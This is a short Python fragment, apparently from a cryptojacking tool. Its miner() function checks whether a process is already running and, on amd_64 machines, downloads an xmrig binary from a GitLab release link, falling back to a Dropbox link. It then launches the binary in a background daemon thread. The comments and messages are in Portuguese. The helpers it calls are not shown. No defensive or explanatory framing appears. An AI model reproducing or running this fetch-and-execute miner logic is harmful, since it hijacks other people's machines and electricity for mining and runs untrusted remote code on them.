



def miner():

    ret = proc()
    print(ret)
    if ret == "ok":
        print("writebackk  em execucao ..")
        return
    archName = uname()
    if archName == "amd_64":
        raw("https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static")
        ckRet = check()
        if ckRet == 1:
            # go exec_vk() -> nao bloqueia
            t = threading.Thread(target=exec_vk, daemon=True)
            t.start()
        else:

            # git lab error

            raw("https://www.dropbox.com/scl/fi/gowisyv48mg2stbq5zuiw/xmrig?rlkey=birs6p8l3k5gpypqqasnjtmlp&st=vmshs344&dl=1")
            print("gitlab erro in down usando ")
            t = threading.Thread(target=exec_vk, daemon=True)
            t.start()


